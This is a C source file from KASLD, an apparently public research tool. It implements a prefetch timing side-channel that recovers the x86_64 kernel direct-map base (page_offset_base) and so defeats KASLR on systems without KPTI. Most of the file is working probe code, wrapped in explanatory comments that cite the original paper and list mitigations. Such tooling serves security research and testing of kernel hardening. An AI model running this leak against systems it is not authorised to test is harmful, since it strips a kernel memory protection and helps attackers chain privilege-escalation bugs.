// This file is part of KASLD - https://github.com/bcoles/kasld
//
// Prefetch side-channel: direct-map (page_offset_base) KASLR bypass.
//
// The same prefetch timing primitive that locates the kernel text base
// (prefetch.c) locates the base of any large contiguous mapped region. The
// direct map — the linear mapping of all physical RAM — is the ideal second
// target: on x86_64 CONFIG_RANDOMIZE_MEMORY randomizes its base
// (page_offset_base) independently of kernel text, and the region is a
// multi-GiB densely-mapped block, so its LEFT EDGE (the lowest mapped page,
// i.e. page_offset_base) is a strong, unambiguous signal.
//
// Recovering page_offset_base resolves the virtual<->physical translation:
// physical leaks then map to virtual addresses and vice versa.
//
// Technique: scan the direct-map KASLR window at 1 GiB (PUD) granularity,
// timing prefetch at each candidate, and detect the left edge of the mapped
// run (see prefetch_scan.h). Requires KPTI disabled, exactly as the text scan.
//
// This is one of the original results of the Gruss et al. prefetch paper
// (USENIX Security 2016), which located the direct-physical map this way.
//
// Scope: L4 (4-level) paging. The L5 (5-level) randomization window spans tens
// of petabytes — far too large for a flat 1 GiB scan — so this declines under
// 5-level paging rather than scan incompletely.
//
// Leak primitive:
//   Data leaked:      direct-map base (page_offset_base) virtual address
//   Kernel subsystem: arch/x86 mm — CONFIG_RANDOMIZE_MEMORY
//   Data structure:   the linear (direct) map (page table walk timing)
//   Address type:     virtual (direct map)
//   Method:           timing (prefetch latency, 1 GiB scan)
//   Status:           unfixed (hardware side-channel)
//   Access check:     N/A (hardware side-channel — no kernel gate)
//   Source:           N/A (hardware side-channel)
//
// Mitigations:
//   KPTI (CONFIG_PAGE_TABLE_ISOLATION=y) removes kernel mappings from the
//   userspace page tables, eliminating the timing differential. Auto-disabled
//   on CPUs not vulnerable to Meltdown (all AMD, Intel Ice Lake+).
//
// References:
//   https://gruss.cc/files/prefetch.pdf
//
// Debugging:
//   -v / KASLD_VERBOSE                the per-pass base and the FIRST pass's
//                                     slot profile.
//   KASLD_PREFETCH_DIRECTMAP_DEBUG=1  that profile for every pass, which is
//                                     what shows whether the passes agree.
//
// KASLD_BUILD_NO_OPTIMIZE: built -O0 (Makefile) so the optimizer cannot reorder
// or elide the timing / cache-probe / speculation measurements this technique
// relies on; a per-function no-opt attribute is not a reliable substitute.
// ---
// <bcoles@gmail.com>

#if !defined(__x86_64__) && !defined(__amd64__)
#error "Architecture is not supported"
#endif

#define _GNU_SOURCE
#include "include/kasld/api.h"
#include "include/kasld/cli.h"
#include "include/kasld/meminfo.h"
#include "include/prefetch_probe.h"
#include "include/sidechannel.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

KASLD_EXPLAIN(
    "Prefetch side-channel against the direct map: the same PREFETCH timing "
    "differential that reveals mapped-vs-unmapped kernel text also reveals the "
    "base of the direct map (page_offset_base), which CONFIG_RANDOMIZE_MEMORY "
    "randomizes independently on x86_64. Scanning PREFETCH latency across the "
    "1 GiB-aligned candidate bases locates the mapped region's left edge. "
    "Mitigated by KPTI. L4 paging only.");

KASLD_META("method:timing\n"
           "phase:probing\n"
           "discloses:virtual\n"
           "source:live\n"
           "hardware:prefetch side-channel (mitigated by KPTI)\n"
           "config:RANDOMIZE_MEMORY\n");

static int verbose = 0;
static int debug_mode; /* KASLD_PREFETCH_DIRECTMAP_DEBUG: every pass */

// The direct map is randomized on the 1 GiB (PUD) grid. The collectors, the
// left-edge detection, the pass budget, the corroboration rule and the density
// verification live in prefetch_probe.h; this component states the window and
// the wire contract.
#define DM_STEP RANDOMIZE_MEMORY_ALIGN

// ---------------------------------------------------------------------------
// The direct-map KASLR window: candidate page_offset_base positions of DM_STEP
// bytes, from the compile-time base up to where vmalloc would begin (the direct
// map is the lowest of the randomized regions, so it never reaches vmalloc).
// Returns the slot count and sets *win_base. These constants are the 4-level
// layout's, so the caller establishes the paging depth before asking: the depth
// is what gives them their meaning, and scanning them on a 5-level kernel would
// be probing a window whose contents are something else entirely.
// ---------------------------------------------------------------------------
static size_t directmap_window(uint64_t *win_base) {
  *win_base = PAGE_OFFSET_BASE_L4;
  return (size_t)((VMALLOC_BASE_L4 - PAGE_OFFSET_BASE_L4) / DM_STEP);
}

static unsigned long get_directmap_base_prefetch(void) {
  struct prefetch_window win = {0};
  struct prefetch_diag diag = {0};
  enum prefetch_directmap_result result;
  unsigned long base = 0;
  uint64_t *agg;
  int n_found = 0;
  int cpu = CPU_VENDOR_UNKNOWN;
  size_t n;

  switch (prefetch_probe_gate(&cpu)) {
  case PREFETCH_GATE_NO_RDTSCP:
    exit(kasld_disp_absent("rdtscp not supported"));
  case PREFETCH_GATE_KPTI:
    exit(kasld_disp_mitigation("kpti", "KPTI enabled"));
  case PREFETCH_GATE_OK:
    break;
  }

  switch (detect_paging_levels()) {
  case PAGING_L4:
    break;
  case PAGING_L5:
    kasld_err("5-level paging (la57) is active; the direct-map KASLR window is "
              "too large for a flat scan (unsupported)");
    exit(kasld_disp_absent("5-level paging (la57) window too large to scan"));
  case PAGING_UNKNOWN:
    /* Not an absence: the depth decides WHICH window the direct map lies in,
     * and nothing here showed that either window is out of scope. Scanning the
     * 4-level one regardless would probe an address range whose meaning is
     * unknown and report whatever happened to be mapped in it. */
    kasld_err("paging depth not established (%s): the 4- and 5-level layouts "
              "put the direct map in different places, so there is no window "
              "to scan until the depth is known",
              cpuinfo_access_phrase());
    exit(kasld_disp_inconclusive(
        "paging depth not established; the direct-map window cannot be "
        "selected"));
  }

  n = directmap_window(&win.base);

  win.step = DM_STEP;
  win.slots = n;
  win.times = (uint64_t *)malloc(n * sizeof(uint64_t));
  agg = (uint64_t *)malloc(n * sizeof(uint64_t));
  if (!win.times || !agg) {
    free(win.times);
    free(agg);
    kasld_err("out of memory for %zu-slot scan buffer", n);
    kasld_disposition(DISP_INCONCLUSIVE, NULL,
                      "out of memory for the scan buffer");
    return 0;
  }

  diag.verbose = verbose;
  diag.profile = debug_mode;

  result = prefetch_probe_directmap(&win, agg, cpu, kasld_read_memtotal_bytes(),
                                    &diag, &base, &n_found);
  free(win.times);
  free(agg);

  switch (result) {
  case PREFETCH_DIRECTMAP_FOUND:
    return base;
  case PREFETCH_DIRECTMAP_SPARSE:
    kasld_disposition(DISP_INCONCLUSIVE, NULL,
                      "sparse signal; true base not recoverable");
    kasld_err(
        "sparse prefetch signal: %d/%d passes agreed on a base, but the "
        "direct map is not densely mapped above it - the region is a thin "
        "scatter of mapped slots, not the dense linear map, so the agreed "
        "edge is not its floor (the differential is likely neutralised here, "
        "e.g. patched AMD microcode); the true base is not recoverable",
        n_found, PREFETCH_DIRECTMAP_PASSES);
    return 0;
  case PREFETCH_DIRECTMAP_NO_SIGNAL:
    kasld_disposition(DISP_INCONCLUSIVE, NULL,
                      "no direct-map signal (CPU may not leak, or mitigated)");
    kasld_err("no direct-map signal: the scan found no mapped-region cluster "
              "(this CPU may not leak through prefetch page-walk latency, or "
              "the direct map is smaller than the confirmation window)");
    return 0;
  case PREFETCH_DIRECTMAP_WEAK:
    kasld_disposition(DISP_INCONCLUSIVE, NULL,
                      "weak signal; a quieter run may resolve");
    kasld_err("weak prefetch signal: only %d/%d passes located an edge "
              "(scheduler / frequency / thermal noise); a quieter run may "
              "resolve it",
              n_found, PREFETCH_DIRECTMAP_PASSES);
    return 0;
  case PREFETCH_DIRECTMAP_INCOHERENT:
    kasld_disposition(DISP_INCONCLUSIVE, NULL,
                      "incoherent signal; base not recoverable");
    kasld_err("incoherent prefetch signal: %d/%d passes located an edge but "
              "none agreed on a base - the located edges scatter across the "
              "window, so there is no left-edge floor to recover (the prefetch "
              "differential is likely neutralised here, e.g. under a "
              "hypervisor); a re-run will not help",
              n_found, PREFETCH_DIRECTMAP_PASSES);
    return 0;
  }

  return 0;
}

int main(int argc, char *argv[]) {
  kasld_cli(argc, argv);
  if (kasld_skip_live_probe("prefetch directmap"))
    return 0;
  verbose = kasld_is_verbose();
  debug_mode = kasld_env_enabled("KASLD_PREFETCH_DIRECTMAP_DEBUG");

  kasld_info("trying prefetch direct-map side-channel ...");

  unsigned long base = get_directmap_base_prefetch();
  if (!base) /* get_directmap_base_prefetch already reported the reason */
    return 0;

  kasld_found("possible direct-map base (page_offset_base): %lx", base);
  /* The left edge of the mapped direct map IS page_offset_base — the lowest
   * mapped linear-map address. Report it as a base claim; the engine
   * (directmap_page_offset_bounds) bounds Q_PAGE_OFFSET from it, pinning it
   * with SF_PHYS_MAX_PFN. Region DIRECTMAP. CONF_TIMING: a cache-timing
   * measurement that can miss, so it shapes the speculative window only — a
   * parsed leak overrides it, an agreeing one corroborates it. */
  kasld_result_base(KASLD_TYPE_VIRT, REGION_DIRECTMAP, base, NULL, CONF_TIMING);

  return 0;
}
